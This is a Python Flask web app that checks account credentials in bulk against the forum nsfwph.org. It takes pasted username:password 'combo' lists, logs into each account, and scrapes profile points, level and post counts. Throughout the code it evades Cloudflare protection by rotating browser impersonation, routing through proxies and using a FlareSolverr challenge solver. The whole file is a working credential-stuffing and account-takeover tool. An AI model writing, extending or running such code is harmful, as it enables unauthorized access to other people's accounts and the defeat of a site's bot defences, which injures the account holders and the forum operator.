import os, re, time, json, random, threading
from urllib.parse import urljoin, urlparse
from bs4 import BeautifulSoup
from curl_cffi import requests as creq
from flask import Flask, request, jsonify, render_template

app = Flask(__name__)

BASE_URL = "https://nsfwph.org"
DELAY = float(os.environ.get("DELAY", "3"))
TIMEOUT = 25

# You can set these environment variables on Render to bypass Cloudflare
SOLVER = os.environ.get("FLARESOLVERR_URL", "").strip()
PROXY = os.environ.get("PROXY_URL", "").strip()

IMPERSONATIONS = ["chrome124", "chrome123", "chrome120", "chrome110", "safari17_0", "edge101"]

LOCK = threading.Lock()
CLEARANCE = {"ua": None, "cookies": {}, "ts": 0}
CLEARANCE_TTL = 1500

CHALLENGE_MARKERS = ("just a moment", "checking your browser", "cf-chl",
                     "enable javascript and cookies", "verify you are human",
                     "attention required", "captcha", "hcaptcha", "turnstile")

class ChallengeError(Exception):
    pass

def new_session(impersonate=None):
    s = creq.Session(impersonate=impersonate or random.choice(IMPERSONATIONS))
    if PROXY:
        s.proxies = {"http": PROXY, "https": PROXY}
    s.headers.update({
        "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "Accept-Language": "en-US,en;q=0.9",
        "Upgrade-Insecure-Requests": "1",
    })
    return s

def is_challenge(status, body):
    if status in (403, 429, 503):
        return True
    if not body:
        return True
    low = body.lower()
    return any(m in low for m in CHALLENGE_MARKERS) and "logout" not in low

def solve_challenge(url):
    if not SOLVER:
        return None
    try:
        r = creq.post(SOLVER.rstrip("/") + "/v1",
                      json={"cmd": "request.get", "url": url, "maxTimeout": 60000},
                      timeout=95)
        d = r.json()
        if d.get("status") != "ok":
            return None
        sol = d.get("solution") or {}
        cookies = {c["name"]: c["value"] for c in sol.get("cookies", [])}
        return sol.get("userAgent"), cookies
    except Exception:
        return None

def apply_clearance(session):
    if not CLEARANCE["cookies"]:
        return False
    for k, v in CLEARANCE["cookies"].items():
        try:
            session.cookies.set(k, v, domain="nsfwph.org")
        except Exception:
            pass
    if CLEARANCE["ua"]:
        session.headers["User-Agent"] = CLEARANCE["ua"]
    return True

def get_page(session, url):
    last = None
    for attempt in range(4):
        if attempt == 0:
            apply_clearance(session)
        try:
            r = session.get(url, timeout=TIMEOUT, allow_redirects=True)
        except Exception as e:
            last = f"REQUEST ERROR: {e}"
            time.sleep(1.5 + attempt)
            continue
        if not is_challenge(r.status_code, r.text):
            return r
        last = f"BLOCKED {r.status_code}"

        if attempt == 1 and SOLVER:
            with LOCK:
                fresh = (time.time() - CLEARANCE["ts"]) > CLEARANCE_TTL or not CLEARANCE["cookies"]
                if fresh:
                    got = solve_challenge(url)
                    if got:
                        CLEARANCE["ua"], CLEARANCE["cookies"], CLEARANCE["ts"] = got[0], got[1], time.time()
                apply_clearance(session)

        # Removed `session.impersonate = ...` as curl_cffi does not support changing it on the fly.
        time.sleep(2 + attempt * 1.5 + random.uniform(0, 1.2))

    raise ChallengeError(last or "BLOCKED")

def looks_like_login(response):
    if response is None:
        return True
    if "/login" in response.url.lower():
        return True
    low = response.text.lower()
    return "logout" not in low and 'type="password"' in low

def get_login_form(response):
    soup = BeautifulSoup(response.text, "html.parser")
    form = soup.find("form", id="pageLogin")
    if form is None:
        for cand in soup.find_all("form"):
            if cand.find("input", attrs={"name": "login"}) and cand.find("input", attrs={"name": "password"}):
                form = cand
                break
    return form

def login_account(session, username, password):
    try:
        response = get_page(session, urljoin(BASE_URL, "/login/"))
    except ChallengeError as e:
        return False, f"CLOUDFLARE BLOCKED ({e})"

    if looks_like_login(response) and "logout" in response.text.lower():
        return True, "ALREADY LOGGED IN"

    form = get_login_form(response)
    if form is None:
        return False, "FORM NOT FOUND"

    submit_url = urljoin(response.url, form.get("action", "/login/login"))
    data = {}
    for inp in form.find_all("input"):
        name = inp.get("name")
        if not name:
            continue
        if inp.get("type", "text").lower() in ("hidden", "submit"):
            data[name] = inp.get("value", "")
    data.update({"login": username, "password": password, "remember": "1"})
    data.setdefault("cookie_check", "1")
    data.setdefault("redirect", "/account/")

    try:
        r = session.post(submit_url, data=data, timeout=TIMEOUT, allow_redirects=True,
                         headers={"Referer": response.url, "Origin": BASE_URL,
                                  "Content-Type": "application/x-www-form-urlencoded"})
    except Exception as e:
        return False, f"LOGIN REQUEST ERROR: {e}"

    if is_challenge(r.status_code, r.text):
        return False, f"CLOUDFLARE BLOCKED ON POST ({r.status_code})"

    try:
        acc = get_page(session, BASE_URL + "/account/")
    except ChallengeError:
        return False, "CLOUDFLARE BLOCKED ON ACCOUNT PAGE"

    if looks_like_login(acc) or "logout" not in acc.text.lower():
        return False, "LOGIN FAILED (wrong password or token rejected)"
    return True, "LOGIN SUCCESSFUL"

# ============================================================
# SCRAPING LOGIC
# ============================================================

def find_profile_url(session, username):
    try:
        response = get_page(session, BASE_URL + "/account/")
    except ChallengeError:
        return None

    if response is None or looks_like_login(response): return None
    soup = BeautifulSoup(response.text, "html.parser")
    username_lower = username.strip().lower()

    for a in soup.find_all("a", href=True):
        text = a.get_text(" ", strip=True)
        href = a.get("href", "")
        if text.lower() == username_lower and "/members/" in href:
            return urljoin(BASE_URL, href)

    for a in soup.find_all("a", href=True):
        href = a.get("href", "")
        if "/members/" not in href: continue
        full_url = urljoin(BASE_URL, href)
        parsed = urlparse(full_url)
        if parsed.netloc == "nsfwph.org" or parsed.netloc.endswith(".nsfwph.org"):
            return full_url
    return None

def extract_points(html):
    if not html: return None
    soup = BeautifulSoup(html, "html.parser")
    for element in soup.find_all(string=re.compile(r"^\s*Points\s*$", re.I)):
        parent = element.parent
        if parent:
            text = parent.get_text(" ", strip=True)
            match = re.search(r"Points\s*[:\-]?\s*([\d,]+(?:\.\d+)?)", text, re.I)
            if match: return match.group(1)
    for tag in soup.find_all(["li", "div", "dl", "dt", "dd", "aside", "span"]):
        text = tag.get_text(" ", strip=True)
        if not text or len(text) > 500: continue
        match = re.search(r"\bPoints\b\s*[:\-]?\s*([\d,]+(?:\.\d+)?)", text, re.I)
        if match: return match.group(1)
    patterns = [r">Points<[^>]*>\s*([\d,]+)", r"Points\s*</[^>]+>\s*<[^>]+>\s*([\d,]+)", r"Points\s*[:\-]\s*([\d,]+)"]
    for pattern in patterns:
        match = re.search(pattern, html, re.I)
        if match: return match.group(1)
    return None

def extract_labeled_value(soup, labels):
    for dt in soup.find_all("dt"):
        label = dt.get_text(" ", strip=True).strip().lower()
        for wanted in labels:
            if label == wanted.lower():
                dd = dt.find_next_sibling("dd")
                if dd:
                    value = dd.get_text(" ", strip=True)
                    if value: return value
    for element in soup.find_all(string=re.compile("|".join(re.escape(x) for x in labels), re.I)):
        parent = element.parent
        if parent is None: continue
        text = parent.get_text(" ", strip=True)
        for wanted in labels:
            pattern = r"\b" + re.escape(wanted) + r"\s*[:\-]?\s*(.+)"
            match = re.search(pattern, text, re.I)
            if match:
                value = match.group(1).strip()
                if value: return value
        next_element = parent.find_next()
        if next_element:
            value = next_element.get_text(" ", strip=True)
            if value and value.lower() not in [x.lower() for x in labels]:
                return value
    return None

def extract_number_by_label(soup, labels):
    for dt in soup.find_all("dt"):
        label = dt.get_text(" ", strip=True).lower()
        if not any(label == wanted.lower() or wanted.lower() in label for wanted in labels): continue
        dd = dt.find_next_sibling("dd")
        if dd:
            value = dd.get_text(" ", strip=True)
            match = re.search(r"[\d,]+(?:\.\d+)?", value)
            if match: return match.group(0)
    full_text = soup.get_text(" ", strip=True)
    for label in labels:
        pattern = r"\b" + re.escape(label) + r"\b\s*[:\-]?\s*([\d,]+(?:\.\d+)?)"
        match = re.search(pattern, full_text, re.I)
        if match: return match.group(1)
    return None

def extract_forum_level(soup, username):
    selectors = [".memberHeader-blurb", ".memberTooltip-blurb", ".userTitle", ".memberHeader-userTitle", ".memberTooltip-userTitle", ".userTitle-rank"]
    for selector in selectors:
        for element in soup.select(selector):
            value = element.get_text(" ", strip=True)
            if not value or value.lower() == username.lower() or len(value) > 100: continue
            return value
    for element in soup.find_all(class_=re.compile(r"(title|blurb|rank)", re.I)):
        value = element.get_text(" ", strip=True)
        if not value or value.lower() == username.lower() or len(value) > 100: continue
        ignored = ["joined", "last seen", "posts", "reaction", "points", "message"]
        if value.lower() in ignored: continue
        return value
    joined_element = soup.find(string=re.compile(r"^\s*Joined\s*:?", re.I))
    if joined_element:
        parent = joined_element.parent
        if parent:
            container = parent.parent
            if container:
                text = container.get_text(" ", strip=True)
                match = re.search(r"^(.+?)\s+Joined\s*:?", text, re.I)
                if match:
                    value = match.group(1).strip()
                    if value and value.lower() != username.lower(): return value
    return None

def extract_profile_stats(html, username):
    if not html:
        return {"forum_level": None, "joined": None, "last_seen": None, "posts": None, "reaction": None, "points": None}
    soup = BeautifulSoup(html, "html.parser")
    forum_level = extract_forum_level(soup, username)
    joined = extract_labeled_value(soup, ["Joined"])
    if joined: joined = re.split(r"\bLast seen\b|\bPosts?\b|\bReaction\b|\bPoints\b", joined, flags=re.I)[0].strip()
    last_seen = extract_labeled_value(soup, ["Last seen"])
    if last_seen: last_seen = re.split(r"\bPosts?\b|\bReaction\b|\bPoints\b", last_seen, flags=re.I)[0].strip()
    posts = extract_number_by_label(soup, ["Posts", "Messages"])
    reaction = extract_number_by_label(soup, ["Reaction", "Reaction score", "Reaction Score"])
    points = extract_points(html)
    return {"forum_level": forum_level, "joined": joined, "last_seen": last_seen, "posts": posts, "reaction": reaction, "points": points}

def check_authenticated_pages(session, username):
    try:
        profile_url = find_profile_url(session, username)
        if not profile_url: return (None, "PROFILE NOT FOUND")
        
        response = get_page(session, profile_url)
        if response is None: return (None, "PROFILE REQUEST ERROR")
        
        profile_stats = extract_profile_stats(response.text, username)

        if profile_stats["points"] is None:
            for path in ["/", "/account/", "/account/account-details/"]:
                url = urljoin(BASE_URL, path)
                page_response = get_page(session, url)
                if page_response is None: continue
                points = extract_points(page_response.text)
                if points is not None:
                    profile_stats["points"] = points
                    break

        about_url = profile_url.rstrip("/") + "/about"
        about_response = get_page(session, about_url)
        if about_response is not None:
            about_stats = extract_profile_stats(about_response.text, username)
            for key in profile_stats:
                if profile_stats[key] is None and about_stats.get(key) is not None:
                    profile_stats[key] = about_stats[key]

        found_any = any(value is not None for value in profile_stats.values())
        if not found_any: return (None, "PROFILE DATA NOT FOUND")
        return (profile_stats, profile_url)
    except ChallengeError:
        return (None, "CLOUDFLARE BLOCK DURING PROFILE CHECK")

def check_account(username, password):
    session = new_session()
    try:
        logged_in, status = login_account(session, username, password)
        if not logged_in: return (None, status)
        
        profile_data, source = check_authenticated_pages(session, username)
        if profile_data is None: return (None, source)
        return (profile_data, None)
    except Exception as e:
        return (None, f"ERROR: {e}")

# ============================================================
# ROUTES
# ============================================================
@app.route('/')
def index():
    return render_template('index.html')

@app.route('/check', methods=['POST'])
def api_check():
    data = request.json
    raw_accounts = data.get('accounts', '')
    accounts = []
    
    for line in raw_accounts.splitlines():
        line = line.strip()
        if not line or line.startswith("#") or ":" not in line: continue
        username, password = line.split(":", 1)
        username, password = username.strip(), password.strip()
        if username: accounts.append((username, password))
    
    if not accounts:
        return jsonify({"error": "No valid accounts found"}), 400

    def generate():
        for index, (username, password) in enumerate(accounts, 1):
            yield json.dumps({"type": "log", "message": f"[{index}/{len(accounts)}] Targeting: {username}", "level": "warning"}) + "\n"
            
            profile_data, error = check_account(username, password)
            
            if profile_data:
                yield json.dumps({
                    "type": "result",
                    "username": username,
                    "combo": f"{username}:{password}",
                    "forum_level": profile_data.get('forum_level', 'N/A'),
                    "points": profile_data.get('points', '0'),
                    "joined": profile_data.get('joined', 'N/A'),
                    "posts": profile_data.get('posts', '0')
                }) + "\n"
            else:
                yield json.dumps({"type": "error", "username": username, "message": error}) + "\n"
            
            if index < len(accounts):
                time.sleep(DELAY)
                
        yield json.dumps({"type": "done"}) + "\n"

    return app.response_class(generate(), mimetype='application/json')

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port)
